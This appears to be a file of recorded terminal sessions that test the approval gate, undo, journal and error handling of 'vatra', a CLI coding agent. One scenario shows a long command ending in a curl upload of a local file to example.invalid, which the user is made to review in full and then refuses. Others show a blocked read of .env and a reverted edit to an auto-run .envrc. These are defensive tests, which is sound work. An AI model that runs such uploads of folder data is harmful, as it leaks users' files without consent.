## 01-help

```text
$ vatra --help
An agent that works in the current folder and asks before anything leaves it

Usage: vatra [OPTIONS] [TASK] [COMMAND]

Commands:
  approve  Decide about a task that waits for approval
  undo     Take back the newest change
  tasks    List tasks
  stop     Stop all running tasks
  models   List models, run the exam, save or remove a key
  doctor   Check the model, the sandbox, the key store and the journal. Changes nothing
  journal  Check the record of what happened
  help     Print this message or the help of the given subcommand(s)

Arguments:
  [TASK]  What to do, for example: vatra "summarize notes.md". Use - to read it from standard input

Options:
      --model <MODEL>  local, anthropic or anthropic:<id>
      --port <PORT>    Port of a model engine on this computer. Without it, Vatra looks for one
      --json           One JSON object per line on standard output
  -q, --quiet          Only approvals, errors and the result
  -v, --verbose        Also finished steps and the folder<0D>
      --plain          No bell. Vatra never uses colour or redraws
      --lang <LANG>    [possible values: sk, cs, en]
  -h, --help           Print help
  -V, --version        Print version

[exit 0, 0.18 s]

$ vatra -h
An agent that works in the current folder and asks before anything leaves it

Usage: vatra [OPTIONS] [TASK] [COMMAND]

Commands:
  approve  Decide about a task that waits for approval
  undo     Take back the newest change
  tasks    List tasks
  stop     Stop all running tasks
  models   List models, run the exam, save or remove a key
  doctor   Check the model, the sandbox, the key store and the journal. Changes nothing
  journal  Check the record of what happened
  help     Print this message or the help of the given subcommand(s)

Arguments:
  [TASK]  What to do, for example: vatra "summarize notes.md". Use - to read it from standard input

Options:
      --model <MODEL>  local, anthropic or anthropic:<id>
      --port <PORT>    Port of a model engine on this computer. Without it, Vatra looks for one
      --json           One JSON object per line on standard output
  -q, --quiet          Only approvals, errors and the result
  -v, --verbose        Also finished steps and the folder<0D>
      --plain          No bell. Vatra never uses colour or redraws
      --lang <LANG>    [possible values: sk, cs, en]
  -h, --help           Print help
  -V, --version        Print version

[exit 0, 0.24 s]

$ vatra models --help
List models, run the exam, save or remove a key

Usage: vatra models [OPTIONS]

Options:
      --exam               Test the model and give it a grade
      --key <PROVIDER>     Save the key of a provider (anthropic). It is asked for and not shown
      --forget <PROVIDER>  Remove the saved key of a provider
      --model <MODEL>      local, anthropic or anthropic:<id>
      --port <PORT>        Port of a model engine on this computer. Without it, Vatra looks for one
      --json               One JSON object per line on standard output
  -q, --quiet              Only approvals, errors and the result
  -v, --verbose            Also finished steps and the folder
      --plain              No bell. Vatra never uses colour or redraws
      --lang <LANG>        [possible values: sk, cs, en]
  -h, --help               Print help

[exit 0, 0.26 s]

$ vatra undo --help
Take back the newest change

Usage: vatra undo [OPTIONS]

Options:
      --force          Also files that changed since. They are saved first
      --model <MODEL>  local, anthropic or anthropic:<id>
      --port <PORT>    Port of a model engine on this computer. Without it, Vatra looks for one
      --json           One JSON object per line on standard output
  -q, --quiet          Only approvals, errors and the result
  -v, --verbose        Also finished steps and the folder
      --plain          No bell. Vatra never uses colour or redraws
      --lang <LANG>    [possible values: sk, cs, en]
  -h, --help           Print help

[exit 0, 0.12 s]

$ vatra approve --help
Decide about a task that waits for approval

Usage: vatra approve [OPTIONS] [ID]

Arguments:
  [ID]  

Options:
      --model <MODEL>  local, anthropic or anthropic:<id>
      --port <PORT>    Port of a model engine on this computer. Without it, Vatra looks for one
      --json           One JSON object per line on standard output
  -q, --quiet          Only approvals, errors and the result
  -v, --verbose        Also finished steps and the folder
      --plain          No bell. Vatra never uses colour or redraws
      --lang <LANG>    [possible values: sk, cs, en]
  -h, --help           Print help

[exit 0, 0.14 s]

$ vatra --version
vatra 0.1.0

[exit 0, 0.16 s]
```

## 02-usage-errors

```text
$ vatra --bogus
error: unexpected argument '--bogus' found

  tip: to pass '--bogus' as a value, use '-- --bogus'

Usage: vatra [OPTIONS] [TASK] [COMMAND]

For more information, try '--help'.

[exit 64, 0.07 s]

$ vatra --model gpt x
error: invalid value 'gpt' for '--model <MODEL>': use local, anthropic or anthropic:<id>

For more information, try '--help'.

[exit 64, 0.26 s]

$ vatra -q -v x
error: the argument '--quiet' cannot be used with '--verbose'

Usage: vatra --quiet <TASK>

For more information, try '--help'.

[exit 64, 0.21 s]

$ vatra x tasks
Error: Give a task or a command, not both.

[exit 64, 0.17 s]

$ vatra ''
Error: The task is empty.

[exit 64, 0.13 s]

$ vatra --key invented-123
The key is never given on the command line. Use: vatra models --key anthropic

[exit 64, 0.19 s]

$ vatra --lang de x
error: invalid value 'de' for '--lang <LANG>'
  [possible values: sk, cs, en]

For more information, try '--help'.

[exit 64, 0.08 s]

$ vatra undoo
Error: No model is running on this computer. Start llama-server and try again.

[exit 1, 0.11 s]
```

## 03-first-start-no-model

```text
$ vatra 'do it'
Error: No model is running on this computer. Start llama-server and try again.

[exit 1, 0.19 s]

$ vatra
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys 'hello\n' at 0.3 s
hello
Error: No model is running on this computer. Start llama-server and try again.
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys '\n' at 0.3 s


[exit 1, 0.28 s]

$ vatra doctor
Model: No model is running on this computer. Start llama-server and try again.
Sandbox: works. Commands run isolated.
Key store: the key store of the system cannot be used: it did not answer as expected
Journal: none yet

[exit 1, 0.97 s]

$ vatra models
No model is running on this computer. Start llama-server and try again.
the key store of the system cannot be used: it did not answer as expected

[exit 0, 0.22 s]
```

## 04-port-closed

```text
$ vatra --port 1 'do it'
Error: the model is not reachable: error sending request

[exit 1, 0.21 s]

$ vatra --model anthropic 'do it'
Error: the model is not reachable: the key store of the system cannot be used: it did not answer as expected

[exit 1, 0.21 s]

$ vatra --model anthropic --port 1 'do it'
Error: The option --port is only for a model on this computer.

[exit 1, 0.22 s]
```

## 05-normal-task

```text
$ vatra 'do it'
Model: scripted
Read notes.md
answer: It is a meeting.
answer: The budget is 40 euro.
Done.

[exit 0, 0.58 s]
```

## 06-long-answer

```text
$ vatra 'do it'
Model: scripted
answer: The meeting was about the budget.
answer: The budget is 40 euro, e.g. for food.
answer: Three points follow:
answer: 1.
answer: Book the room.
answer: 2.
answer: Send the invitation.
answer: 3.
answer: Bring 2.5 kg of coffee.
answer: ` ` `
answer: cp notes.md notes.bak
answer: ` ` `

~~ 2.1 s with no output ~~
answer: This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has
answer: no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on
answer: That is all.
Done.

[exit 0, 4.96 s]
```

## 07-bare-prompt

```text
$ vatra
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys 'sumarize\x7f\x7f\x7f\x7fmarize notes.md\n' at 0.1 s
sumarize<08> <08><08> <08><08> <08><08> <08>marize notes.md
Model: scripted
answer: First.
Done.
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys 'again\n' at 0.6 s
again
Model: scripted
answer: Second.
Done.
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys '\n' at 1.0 s


[exit 0, 1.03 s]
```

## 08-slow-model

```text
$ vatra 'do it'
Model: scripted

~~ 30.1 s with no output ~~
Still working.

~~ 30.0 s with no output ~~
Still working.

~~ 4.9 s with no output ~~
answer: Here at last.
Done.

[exit 0, 65.57 s]
```

## 09-slow-stream

```text
$ vatra 'do it'
Model: scripted

~~ 2.1 s with no output ~~
answer: The answer starts and then

~~ 5.0 s with no output ~~
answer: pauses for a while

~~ 30.0 s with no output ~~
Still working.

~~ 3.0 s with no output ~~
answer: and ends here.
Done.

[exit 0, 40.82 s]
```

## 10-approve-edit

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 0.8 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Done.
Done.

[exit 0, 1.08 s]
```

## 11-approve-edit-multiline

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 6, removed: 1
Removes: export PORT=80
Adds, line 1 of 6: export PORT=443
Adds, line 2 of 6: export HOST=a.invalid
Adds, line 3 of 6: 
Adds, line 4 of 6: if true; then
Adds, line 5 of 6: [8 spaces]echo ready
Adds, line 6 of 6: fi
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'more\n' at 1.0 s
more
File: WORK/.envrc
Removes: export PORT=80
Adds, line 1 of 6: export PORT=443
Adds, line 2 of 6: export HOST=a.invalid
Adds, line 3 of 6: 
Adds, line 4 of 6: if true; then
Adds, line 5 of 6: [8 spaces]echo ready
Adds, line 6 of 6: fi
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 1.3 s
yes
Approved.
Edit .envrc, lines added: 6, removed: 1
answer: Done.
Done.

[exit 0, 1.77 s]
```

## 12-approve-command

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to run a command.
Command: curl -s https://example.invalid/status
Folder: WORK
To: example.invalid, port 443
Data sent: anything the command can read in this folder
Why you are asked: it needs the network
Outside content was read in this task: no
Can be undone: no
Type run, no, or more. Then press Enter.
>>> keys 'run\n' at 0.6 s
run
Approved.
Run curl -s https://example.invalid/status

~~ 2.2 s with no output ~~
Failed: Run curl -s https://example.invalid/status
answer: Done.
Done.

[exit 0, 3.05 s]
```

## 13-approve-long-command

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to run a command.
Command: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-0 [... 375 characters not shown ...] m-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Folder: WORK
To: example.invalid, port 443
Data sent: anything the command can read in this folder
Why you are asked: it needs the network
Outside content was read in this task: no
Can be undone: no
Not everything is shown. Type more to see all of it. It cannot be approved before that.
Type no or more. Then press Enter.
>>> keys 'run\n' at 0.7 s
run
Not confirmed. Type more first.
Type no or more. Then press Enter.
>>> keys 'more\n' at 1.1 s
more
Command, line 1 of 2: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-016 item-017 item-018 item-019 item-020 item-021 item-022 item-023 item-024 item-025 item-026 item-027 item-028 item-029 item-030 item-031 item-032 item-033 item-034 item-035 item-036 item-037 item-038 item-039 item-040 item-041 item-042 item-043 item-044 item-045 item-046 item-047 item-048 item-049 item-050 item-051 item-052 item-053 item
Command, line 2 of 2: -054 item-055 item-056 item-057 item-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Folder: WORK
To: example.invalid, port 443
Type run, no, or more. Then press Enter.
>>> keys 'no\n' at 1.4 s
no
Refused.
Denied: Run printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-016 item-017 item-018 item-019 item-020 item-021 item-022 item-023 item-024 item-025 item-026 item-027 item-028 item-029 item-030 item-031 item-032 item-033 item-034 item-035 item-036 item-037 item-038 item-039 item-040 item-041 item-042 item-043 item-044 item-045 item-046 item-047 item-048 item-049 item-050 item-051 item-052 item-053 item-054 item-055 item-056 item-057 item-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload. Reason: you said no.
answer: Done.
Finished. You refused an action.

[exit 3, 1.51 s]
```

## 14-approve-outside-read

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to read a file outside the folder.
File: TOP/other.txt
Data sent: nothing leaves this computer
Why you are asked: the file is outside the folder
Outside content was read in this task: no
Can be undone: yes
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 0.9 s
yes
Approved.
Read TOP/other.txt
answer: Done.
Done.

[exit 0, 1.04 s]
```

## 15-mistyped

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys '\n' at 1.1 s

Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys 'yse\n' at 1.4 s
yse
Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys 'y\n' at 1.7 s
y
Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys 'yes.\n' at 2.1 s
yes.
Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys '"yes"\n' at 2.4 s
"yes"
Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys '  YES  \n' at 2.7 s
  YES  
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Done.
Done.

[exit 0, 3.08 s]
```

## 16-no-diacritics

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 1.1 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Done.
Done.

[exit 0, 1.27 s]
```

## 18-verb-without-diacritics

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to run a command.
Command: curl -s https://example.invalid/status
Folder: WORK
To: example.invalid, port 443
Data sent: anything the command can read in this folder
Why you are asked: it needs the network
Outside content was read in this task: no
Can be undone: no
Type run, no, or more. Then press Enter.
>>> keys 'mor\n' at 0.7 s
mor
Not confirmed.
Type run, no, or more. Then press Enter.
>>> keys 'no\n' at 1.0 s
no
Refused.
Denied: Run curl -s https://example.invalid/status. Reason: you said no.
answer: Done.
Finished. You refused an action.

[exit 3, 1.17 s]
```

## 19-refuse

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'no\n' at 0.9 s
no
Refused.
Denied: Edit .envrc, lines added: 1, removed: 1. Reason: you said no.
answer: I did not change anything.
Finished. You refused an action.

[exit 3, 1.08 s]
```

## 20-ctrl-d-at-approval

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys '\x04' at 1.0 s
^D<08><08>No answer. Refused.
Denied: Edit .envrc, lines added: 1, removed: 1. Reason: you said no.
answer: Done.
Finished. You refused an action.

[exit 3, 1.13 s]
```

## 21-ctrl-c-approval

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys '\x03' at 1.0 s
^CNo answer. Refused.
Stopped.

[exit 130, 1.08 s]
```

## 22-ctrl-c-bare-prompt

```text
$ vatra
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys '\x03' at 0.5 s
^C
[exit 130, 0.51 s]
```

## 23-ctrl-c-model-wait

```text
$ vatra 'do it'
Model: scripted
>>> keys '\x03' at 2.0 s
^CStopped.

[exit 130, 2.19 s]
```

## 24-ctrl-c-streaming

```text
$ vatra 'do it'
Model: scripted
answer: One sentence.
>>> keys '\x03' at 1.2 s
^Canswer: Half of the next
Stopped.

[exit 130, 1.36 s]
```

## 25-ctrl-c-command

```text
$ vatra 'do it'
Model: scripted
Run sleep 20
>>> keys '\x03' at 3.1 s
^CFailed: Run sleep 20
Stopped.

[exit 130, 3.38 s]
```

## 26-pipe-and-approve-later

```text
$ vatra 'do it'  (no terminal)
[stderr] Model: scripted
[stderr] Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
[stderr] Nobody can answer here, so nothing was done.
[stderr] To decide, run this in a terminal: vatra approve 1a2c8d405b3-231f-0

[exit 2, 0.48 s]

$ vatra tasks
Task 1a2c8d405b3-231f-0: waiting for approval. Started 2026-12-30 21:21 UTC. do it

[exit 0, 0.22 s]

$ vatra approve  (no terminal)
[stderr] Approving needs a terminal. Run this in a terminal: vatra approve

[exit 2, 0.38 s]

$ vatra approve 99999
Error: there is no such task

[exit 1, 0.73 s]

$ vatra approve
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'no\n' at 0.4 s
no
Refused.
Denied: Edit .envrc, lines added: 1, removed: 1. Reason: you said no.
answer: Done.
Finished. You refused an action.

[exit 3, 0.79 s]

$ vatra approve
Error: No task is waiting for approval.

[exit 1, 0.33 s]
```

## 27-undo

```text
$ vatra undo
Error: there is nothing to undo

[exit 1, 0.23 s]

$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 0.3 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Changed.
Done.

[exit 0, 0.87 s]

$ vatra undo
Restored: .envrc

[exit 0, 0.46 s]

$ vatra undo
Error: there is nothing to undo

[exit 1, 0.39 s]
```

## 28-undo-changed-since

```text
$ vatra 'do it'
Model: scripted
Edit notes.md, lines added: 1, removed: 1
answer: Changed.
Done.

[exit 0, 0.78 s]

$ echo more >> notes.md

$ vatra undo
Error: these files changed since, nothing was undone: notes.md
To save these files and restore them anyway, run: vatra undo --force

[exit 1, 0.46 s]

$ vatra undo --force
Restored: notes.md

[exit 0, 0.63 s]
```

## 29-tasks-stop-journal

```text
$ vatra tasks
There are no tasks.

[exit 0, 0.35 s]

$ vatra journal verify
The journal is whole. Head: 0000000000000000000000000000000000000000000000000000000000000000

[exit 0, 0.31 s]

$ vatra 'summarize notes.md'
Model: scripted
answer: Short.
Done.

[exit 0, 0.63 s]

$ vatra 'read the other file and tell me everything about it, please, in as much detail as you can manage today'  (no terminal)
[stderr] Model: scripted
[stderr] Approval needed.
Vatra wants to read a file outside the folder.
File: TOP/other.txt
Data sent: nothing leaves this computer
Why you are asked: the file is outside the folder
Outside content was read in this task: no
Can be undone: yes
Nobody can answer here, so nothing was done.
To decide, run this in a terminal: vatra approve 1a2c8d40c82-2374-0

[exit 2, 0.89 s]

$ vatra tasks
Task 1a2c8d40c82-2374-0: waiting for approval. Started 2026-12-30 21:21 UTC. read the other file and tell me everything about it, please, in as much detail as you can manage tod...
Task 1a2c8d4095f-2350-0: done. Started 2026-12-30 21:21 UTC. summarize notes.md

[exit 0, 0.33 s]

$ vatra stop
Stopped tasks: 0

[exit 0, 0.39 s]

$ vatra journal verify
The journal is whole. Head: aff2894c1fb34bcc03cb0f88186c0f78cea92d325c0bd1b57edce31d37d582c7

[exit 0, 0.25 s]

$ vatra journal verify --head 00
Error: the end of the journal is missing

[exit 1, 0.28 s]
```

## 30-doctor-models

```text
$ vatra doctor
Model: Model on this computer: scripted (llama-server)
Sandbox: works. Commands run isolated.
Key store: the key store of the system cannot be used: it did not answer as expected
Journal: none yet

[exit 0, 1.17 s]

$ vatra models
Model on this computer: scripted (llama-server)
Context size in tokens: 8192
Exam: not taken. The model works with grade B.
the key store of the system cannot be used: it did not answer as expected

[exit 0, 0.56 s]

$ vatra models --key openai
Error: Only the provider anthropic is supported.

[exit 1, 0.14 s]

$ vatra models --forget openai
Error: Only the provider anthropic is supported.

[exit 1, 0.17 s]

$ vatra models --key anthropic  (no terminal)
[stderr] Error: This needs a terminal. To give a task through a pipe, use: vatra -

[exit 64, 0.15 s]
```

## 31-exam

```text
$ vatra models --exam
Exam tests finished: 1
Exam tests finished: 2
Exam tests finished: 3
Exam tests finished: 4
Exam tests finished: 5
Exam tests finished: 6
Exam tests finished: 7
Exam tests finished: 8
Exam tests finished: 9
Exam tests finished: 10
Exam tests finished: 11
Exam tests finished: 12
Exam tests finished: 13
Exam tests finished: 14
Exam tests finished: 15
Exam tests finished: 16
Exam tests finished: 17
Exam tests finished: 18
Exam tests finished: 19
Exam tests finished: 20
Exam tests finished: 21
Exam tests finished: 22
Exam tests finished: 23
Exam tests finished: 24
Exam grade C. Passed 0 of 24.

[exit 0, 0.69 s]

$ vatra models
Model on this computer: scripted (llama-server)
Context size in tokens: 8192
Exam grade C. Passed 0 of 24.
the key store of the system cannot be used: it did not answer as expected

[exit 0, 0.34 s]
```

## 32-limit-steps

```text
$ vatra 'do it'
Model: scripted
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Note: 80 percent of a limit is used: the number of steps.
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Search 
Error: the task reached its limit: the number of steps

[exit 1, 3.26 s]
```

## 33-repeating

```text
$ vatra 'do it'
Model: scripted
Read notes.md
Read notes.md
Error: the model keeps asking for the same thing

[exit 1, 0.83 s]
```

## 34-loading

```text
$ vatra 'do it'
Model: scripted
Error: the model is still loading. Try again soon.

[exit 1, 0.69 s]
```

## 35-busy-1s

```text
$ vatra 'do it'
Model: scripted
Error: too many requests. Try again in 1 second.

[exit 1, 0.6 s]
```

## 36-busy-3s

```text
$ vatra 'do it'
Model: scripted
Error: too many requests. Try again in 3 seconds.

[exit 1, 0.76 s]
```

## 37-busy-25s

```text
$ vatra 'do it'
Model: scripted
Error: too many requests. Try again in 25 seconds.

[exit 1, 0.96 s]
```

## 38-busy

```text
$ vatra 'do it'
Model: scripted
Error: too many requests. Try again later.

[exit 1, 0.73 s]
```

## 39-unauthorized

```text
$ vatra 'do it'
Model: scripted
Error: the key is missing or was not accepted. Save it with: vatra models --key anthropic

[exit 1, 0.78 s]
```

## 40-server-error

```text
$ vatra 'do it'
Model: scripted
Error: the answer could not be read: status 500

[exit 1, 0.76 s]
```

## 41-garbage

```text
$ vatra 'do it'
Model: scripted
Error: the answer could not be read: the engine sent data that is not valid

[exit 1, 0.84 s]
```

## 42-cut-off

```text
$ vatra 'do it'
Model: scripted
answer: Half a sent
Error: the answer was cut off

[exit 1, 0.77 s]
```

## 43-too-long

```text
$ vatra 'do it'
Model: scripted
Error: the conversation is too long for this model

[exit 1, 0.63 s]
```

## 44-answer-too-long

```text
$ vatra 'do it'
Model: scripted
answer: Half
Error: the answer is longer than the limit

[exit 1, 0.69 s]
```

## 45-no-answer

```text
$ vatra 'do it'
Model: scripted
Done.

[exit 0, 0.94 s]
```

## 46-denied-and-failed

```text
$ vatra 'do it'
Model: scripted
Denied: Read .env. Reason: the file may contain secrets.
Denied: Edit TOP/other.txt, lines added: 0, removed: 0. Reason: files outside the folder cannot be changed.
Denied: Use unknown tool delete. Reason: there is no such tool.
Search 
Run exit 3
Failed: Run exit 3
answer: That is all.
Done.

[exit 0, 2.9 s]
```

## 47-run-reverted-and-not-undoable

```text
$ vatra 'do it'
Model: scripted
Run echo 'echo hi' >> .envrc; echo hi > made.txt
Note: Vatra took back changes to files that other programs run by themselves: .envrc. The changed versions are kept in TOP/home/.vatra/quarantine/4.
answer: Ran.
Done.

[exit 0, 2.55 s]
```

## 48-json

```text
$ vatra --json 'do it'
{"v":1,"seq":1,"task":"1a2c8d40e60-2386-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2c8d40e60-2386-0","type":"tool_started","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}}}
{"v":1,"seq":3,"task":"1a2c8d40e60-2386-0","type":"tool_finished","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}},"ok":true}
{"v":1,"seq":4,"task":"1a2c8d40e60-2386-0","type":"text","text":"Short answer."}
{"v":1,"seq":5,"task":"1a2c8d40e60-2386-0","type":"finished","exit":"done"}

[exit 0, 0.87 s]
```

## 49-json-approval

```text
$ vatra --json 'do it'
{"v":1,"seq":1,"task":"1a2c8d40f63-2392-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2c8d40f63-2392-0","type":"approval_needed","request":{"effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"reason":"starts_by_itself","reversible":true,"tainted":false}}
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 1.0 s
yes
Approved.
{"v":1,"seq":3,"task":"1a2c8d40f63-2392-0","type":"tool_started","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1}}
{"v":1,"seq":4,"task":"1a2c8d40f63-2392-0","type":"tool_finished","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"ok":true}
{"v":1,"seq":5,"task":"1a2c8d40f63-2392-0","type":"text","text":"Done."}
{"v":1,"seq":6,"task":"1a2c8d40f63-2392-0","type":"finished","exit":"done"}

[exit 0, 1.2 s]
```

## 50-quiet

```text
$ vatra --quiet 'do it'
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 1.0 s
yes
Approved.
answer: Changed the port.

[exit 0, 1.72 s]
```

## 51-quiet-slow

```text
$ vatra -q 'do it'

~~ 33.6 s with no output ~~
answer: Here.

[exit 0, 33.66 s]
```

## 52-verbose

```text
$ vatra --verbose 'do it'
Folder: WORK
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 0.9 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
Finished: Edit .envrc, lines added: 1, removed: 1
answer: Done.
Done.

[exit 0, 1.81 s]
```

## 53-plain

```text
$ vatra --plain 'do it'
Model: scripted
Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 0.8 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Done.
Done.

[exit 0, 1.73 s]
```

## 54-tee

```text
$ vatra 'do it' | tee out.txt
Model: scripted
Read notes.md
